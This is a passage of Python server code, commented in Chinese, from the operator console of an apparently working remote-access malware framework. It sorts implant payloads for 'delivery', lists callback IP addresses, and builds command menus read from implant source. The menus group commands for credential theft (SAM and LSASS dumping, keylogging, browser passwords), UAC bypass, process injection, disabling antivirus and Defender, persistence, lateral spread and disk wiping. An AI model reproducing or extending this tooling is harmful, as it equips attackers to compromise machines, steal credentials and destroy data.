    demo_*、*_probe、uicheck、packtest…），体积从 36 KB 到 9 MB 不等。
    操作员看到 30 多个无语义文件名时无法判断「哪个能用」。这里用命名 +
    扩展名 + 体积三条线索推断：

        lang   cs / linux / apk / src / unknown   轨道
        junk   True 表示不该出现在投递列表里
        label  一句话人话说明
    """
    low = name.lower()
    base, ext = os.path.splitext(low)

    # 操作员从本机上传的载荷（up_<tag>_<原名>）：文件名本身就是他选的，
    # 不该按「测试残留」规则隐藏，也不能凭名字猜轨道，按扩展名给标签。
    if base.startswith("up_"):
        e = os.path.splitext(low)[1]
        if e == ".apk":
            lang = "apk"
        elif e == ".py":
            lang = "linux"
        else:
            lang = "cs"
        return {"lang": lang, "junk": False, "stale": False,
                "uploaded": True,
                "label": "本机上传 · %s（%.1f KB）" % (e.lstrip(".") or "bin",
                                                      size / 1024.0)}

    if ext == ".apk":
        lang = "apk"
    elif ext == ".py":
        lang = "linux"
    elif ext == ".exe":
        lang = "cs"
    else:
        lang = "unknown"

    # 测试残留识别：短名 + 版本名 + 明确带 test/probe/demo/debug 的
    junk_words = ("test", "demo", "probe", "uicheck", "check", "_tmp", "tmp_",
                  "dbg", "debug", "sample", "e2e", "_cli_t", "packtest")
    junk = any(w in base for w in junk_words)
    if not junk and re.match(r"^(t\d+|v\d+[a-z]*|final\d*|zz_ui(_\d+)?|"
                             r"cs_compile_check|yj_cs_[a-z0-9]+)$", base):
        junk = True

    stale = False   # 旧版 C#：能跑但缺能力包，和「测试残留」不是一回事
    if lang == "apk":
        label = "安卓载荷（%.1f KB）" % (size / 1024.0)
    elif lang == "linux":
        label = "Linux 轨 · 单 .py（%.0f KB，curl|python3 可跑）" % (size / 1024.0)
    elif lang == "cs":
        # 当前 C# 产物约 80 KB（含 19 个内置能力包）。比这明显小的是
        # 加能力包之前的旧版本，功能缺一大块，既标出来，也默认隐藏。
        # 免得操作员选中一个「能跑但少一半命令」的旧壳。
        if size >= 78 * 1024:
            label = "C# 轨 · 当前版本（%.0f KB，能力齐全）" % (size / 1024.0)
        else:
            label = "C# 轨 · 旧版本（%.0f KB，缺 19 个内置能力）" % (size / 1024.0)
            stale = True
            junk = True
    else:
        label = "未知格式"
    if junk and not stale:
        label += " · 测试残留"
    return {"lang": lang, "junk": junk, "stale": stale, "label": label}


def _local_ips():
    """列出本机所有可用的 IPv4，供控制台「回连地址」下拉使用。

    为什么不用 socket.gethostbyname(gethostname())：
        Windows 上这条路径经常只返回一个 127.0.0.1 或者干脆抛异常
        （hosts 文件没登记主机名时）。而 UDPSocket connect 到一个
        外部地址，再读 getsockname 拿到的才是真正的出口网卡地址。
        再补上 gethostbyname_ex 的结果，覆盖多网卡 / 虚拟网卡场景。
    """
    ips = []
    try:
        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            # 不会真的发包，只是让内核选出默认出口网卡
            probe.connect(("8.8.8.8", 80))
            ips.append(probe.getsockname()[0])
        finally:
            probe.close()
    except Exception:
        pass
    try:
        for ip in socket.gethostbyname_ex(socket.gethostname())[2]:
            if ip not in ips:
                ips.append(ip)
    except Exception:
        pass
    # 局域网地址排前面，127.0.0.1 放最后
    lan = [i for i in ips if not i.startswith("127.")]
    lo = [i for i in ips if i.startswith("127.")] or ["127.0.0.1"]
    return lan + lo


def _payload_sizes(srv):
    """各形态载荷的真实体积，给控制台和外部 GUI 显示用。

    数据来自 common.sizes 记录的 sizes.json，是「上一次真正构建成功」
    的产物体积。没构建过的形态不出现在返回里——前端拿到空值就显示
    「未构建」，比编一个数字诚实。
    """
    try:
        from ..common import sizes
        raw = sizes.load(srv.cfg)
        return {k: {"bytes": v, "text": sizes.human(v)}
                for k, v in raw.items() if isinstance(v, int) and v > 0}
    except Exception:
        return {}


def _int(v, default, lo=None, hi=None):
    """把 JSON 里的任意值安全转成 int，并夹紧到 [lo, hi]。

    为什么不用 `int(body.get("timeout") or 180)`：JSON 里这个字段可能
    是字符串 "180"、null、`{}`、甚至 "abc"。`int()` 对后两者直接抛
    ValueError / TypeError，一路冒到 dispatch 变成 500「服务器内部错误」，
    而真实原因是「参数类型不对」，操作员会去查服务端，方向完全错。

    夹紧也必要：负数 timeout 会让 wait 立刻超时（表现为「任务永远失败」），
    超大 max_mb 能把服务器内存吃光。
    """
    if v is None or v == "":
        n = default
    else:
        try:
            n = int(v)
        except (TypeError, ValueError):
            n = default
    if lo is not None and n < lo:
        n = lo
    if hi is not None and n > hi:
        n = hi
    return n


def _confine(base, raw):
    """把用户给的路径收敛到 base 目录内，返回绝对路径；越界返回 None。

    为什么必须有这一层：`/api/deliver` 的 body 里 `exe` 和 `bait` 都是
    操作员可控的字符串，早期实现是
        exe_path = body.get("exe")
        if not os.path.isabs(exe_path): exe_path = os.path.join(out_dir, exe_path)
        if os.path.exists(exe_path): ...直接用
    于是传一个绝对路径（/etc/passwd、C:\\Windows\\System32\\config\\SAM）
    就能把服务器上任意文件打进投递产物再下载回来，一个纯粹的
    任意文件读取原语。`bait` 分支同理。

    注意不能用 os.path.abspath 比较，符号链接/`..` 会绕过；
    用 realpath 后再比前缀，且前缀必须是 base + sep（否则 /opt/yitian2
    会被 /opt/yitian 误判为子路径）。
    """
    if not raw:
        return None
    s = str(raw).strip().strip('"').strip("'")
    if not s:
        return None
    base_real = os.path.realpath(base)
    # 只取文件名，彻底丢掉任何目录成分（含 ..\ 与绝对路径）
    cand = os.path.realpath(os.path.join(base_real, os.path.basename(s)))
    if cand != base_real and not cand.startswith(base_real + os.sep):
        return None
    return cand


def _txt(v):
    if v is None:
        return ""
    if isinstance(v, (bytes, bytearray, memoryview)):
        raw = bytes(v)
        # Windows 中文环境下 cmd.exe 输出的是 GBK 字节，不是 UTF-8。
        # 先按 UTF-8 严格解码，失败再回退 GBK，最后才 replace。
        for enc in ("utf-8", "gbk"):
            try:
                return raw.decode(enc)
            except UnicodeDecodeError:
                continue
        return raw.decode("utf-8", "replace")
    return str(v)


def _jsonable(obj):
    if isinstance(obj, dict):
        return {k: _jsonable(v) for k, v in obj.items()}
    if isinstance(obj, (list, tuple)):
        return [_jsonable(v) for v in obj]
    if isinstance(obj, (bytes, bytearray)):
        return base64.b64encode(bytes(obj)).decode()
    return obj


# ---------------------------------------------------------- v2 能力清单 --
# 命令表从源码抠，不手抄。
#
# 手抄的清单一定会落后：这个项目里 C# 载荷现在 94 条命令，Python 轨
# 48 条，加一条新命令要改三个地方（C# switch、Python _cmd_、前端表），
# 任何一处漏改都会让 GUI 亮出一个点下去没反应的按钮。这里直接读源码，
# 改完 C# 立刻反映到接口上，没有中间状态。
_V2_CS_CACHE = {"mtime": 0, "cmds": None}
_V2_PY_CACHE = {"mtime": 0, "cmds": None}

# 命令分组。只影响 GUI 怎么摆按钮，不影响能不能调。
_V2_GROUPS = [
    ("recon", "侦察", ["sysinfo", "ps", "env", "ls", "cat", "pwd", "netstat",
                       "arp", "route", "portscan", "browser", "wifi", "collect"]),
    ("exec", "执行", ["shell", "psh", "memexec", "scrun", "windbg", "open"]),
    ("file", "文件", ["upload", "download", "grab", "rm", "mkdir", "cd"]),
    ("cred", "凭据", ["loot", "samdump", "lsassdump", "wdigest", "cmdkey",
                      "browserpass", "rdp", "pslog", "clipmon", "keylog"]),
    ("privesc", "提权", ["privs", "fodhelper", "comhijack", "wmipersist",
                         "adduser", "rmusr", "asetup"]),
    ("inject", "注入", ["inject", "hollow", "apc", "ppid", "masq", "stealtoken",
                        "blockdlls", "antidump", "hwbp"]),
    ("evasion", "对抗", ["evasion", "unhook", "syscall", "kernel", "amsi",
                         "amsiprov", "etwall", "avkill", "avscan", "av",
                         "defender", "defenderkill", "firewall", "exclude"]),
    ("persist", "驻留", ["persist", "evtpersist", "unpersist", "hide",
                         "memhide", "pebmask", "mask", "sticky", "selfdel"]),
    ("lateral", "横向", ["spread", "lan", "smb", "usb", "flood", "wipe"]),
    ("ctrl", "控制", ["sleep", "kill", "selfdestruct", "help", "packinfo",
                      "packs", "extend", "screenshot", "vs", "msgbox",
                      "wallpaper", "regread", "regwrite", "regdel", "hv"]),
]


def _v2_cs_cmds():
    """C# 载荷支持的命令，从 YjAgent.cs 的 switch 里抠。"""
    import re as _re
    p = os.path.join(os.path.dirname(os.path.abspath(__file__)),
                     "cs", "YjAgent.cs")
    try:
        mt = os.path.getmtime(p)
    except OSError:
        return set()
    if _V2_CS_CACHE["cmds"] is not None and _V2_CS_CACHE["mtime"] == mt:
        return _V2_CS_CACHE["cmds"]
    try:
        with open(p, "r", encoding="utf-8") as fh:
            src = fh.read()
    except OSError:
        return set()
    m = _re.search(r"switch\s*\(\s*cmd\s*\)\s*\{(.*?)\n\s{8}\}", src, _re.S)
    cmds = set(_re.findall(r'case\s+"([a-zA-Z_0-9]+)"', m.group(1))) if m else set()
    _V2_CS_CACHE["mtime"] = mt
    _V2_CS_CACHE["cmds"] = cmds
    return cmds


def _v2_py_cmds():
    """Python 载荷支持的命令：_cmd_ 方法名 + 能力包里的命令。"""
    import re as _re
    base = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
    ap = os.path.join(base, "implant", "agent.py")
    pp = os.path.join(base, "server", "plugins.py")
    try:
        mt = max(os.path.getmtime(ap), os.path.getmtime(pp))
    except OSError:
        return set()
    if _V2_PY_CACHE["cmds"] is not None and _V2_PY_CACHE["mtime"] == mt:
        return _V2_PY_CACHE["cmds"]
    cmds = set()
    try:
        with open(ap, "r", encoding="utf-8") as fh:
            cmds.update(_re.findall(r"def _cmd_([a-zA-Z_0-9]+)\(",
                                    fh.read()))
        with open(pp, "r", encoding="utf-8") as fh:
            src = fh.read()
        for blk in _re.findall(r"COMMANDS\s*=\s*\{(.*?)\}", src, _re.S):
            cmds.update(_re.findall(r'"([a-zA-Z_0-9]+)"\s*:', blk))
    except OSError:
        return set()
    _V2_PY_CACHE["mtime"] = mt
    _V2_PY_CACHE["cmds"] = cmds
    return cmds


def _v2_commands():
    """全部命令 + 每条在哪些载荷轨上可用。

    tracks 是给 GUI 用的：会话的 build 是什么语言，就只亮对应的按钮。
    不分轨的话，操作员在 Python 会话上点「内核层」只会收到一句
    「kernel 只有 C# 载荷有」，白点一次。
    """
    cs = _v2_cs_cmds()
    py = _v2_py_cmds()
    out = []
    for name in sorted(cs | py):
        tracks = []
        if name in cs:
            tracks.append("cs")
        if name in py:
            tracks.append("py")
        out.append({"name": name, "tracks": tracks,
                    "both": len(tracks) == 2})
    return out


def _v2_command_groups():
    """分组表，附上每组里实际存在的命令（源码里没有的自动剔除）。"""
    known = _v2_cs_cmds() | _v2_py_cmds()
    seen = set()
    groups = []
    for gid, title, names in _V2_GROUPS:
        items = [n for n in names if n in known]
        seen.update(items)
        if items:
            groups.append({"id": gid, "title": title, "commands": items})
    rest = sorted(known - seen)
    if rest:
        groups.append({"id": "other", "title": "其他", "commands": rest})
    return groups


def _v2_caps_for(sess):
    """这台机器能跑哪些命令。

    判断依据是会话的 meta：C# 载荷注册时上报的 os 里带 "Windows"，
    Python 轨的 os 是平台字符串。拿不准时按并集给——宁可多亮一个
    按钮让人点一下报错，也不要因为猜错把能用的功能藏起来。
    """
    cs = _v2_cs_cmds()
    py = _v2_py_cmds()
    meta = sess.meta or {}
    lang = (meta.get("lang") or meta.get("track") or "").lower()
    if lang in ("cs", "csharp", "dotnet"):
        return sorted(cs)
    if lang in ("py", "python"):
        return sorted(py)
    return sorted(cs | py)
